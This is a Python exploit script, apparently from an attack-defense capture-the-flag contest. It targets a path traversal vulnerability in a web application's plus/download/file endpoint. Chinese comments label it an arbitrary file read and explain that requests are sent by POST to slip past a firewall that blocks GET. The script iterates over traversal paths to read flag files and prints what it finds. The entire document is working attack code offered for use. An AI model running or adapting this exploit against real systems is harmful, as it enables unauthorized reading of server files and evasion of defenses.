#!/usr/bin/env python3
# fox / AWDU-Web：洞1 plus/download/file 路径穿越任意读
import sys
import requests

IP = sys.argv[1] if len(sys.argv) > 1 else "10.10.10.233"
PORT = sys.argv[2] if len(sys.argv) > 2 else "80"

BASE = f"http://{IP}:{PORT}"

TARGETS = [
    "../../../../../../../../../flag",
    "../../../../../../../../../flag.txt",
    "../../../../../../../../../root/flag",
    "../../../../../../../../../var/www/html/flag",
]


def read_file(relpath):
    # 关键：走 POST，GET 会被防火墙拦掉
    r = requests.post(f"{BASE}/index.php/plus/download/file",
                      data={"name": relpath}, timeout=10)
    return r.status_code, r.text


def main():
    for t in TARGETS:
        try:
            code, body = read_file(t)
        except Exception as e:
            print(f"[-] {t}: {e}")
            continue
        print(f"[*] {t} -> {code}, len={len(body)}")
        if code == 200 and body.strip():
            print(body[:2000])
            if "flag" in body:
                print(f"[+] hit: {t}")
                break


if __name__ == "__main__":
    main()
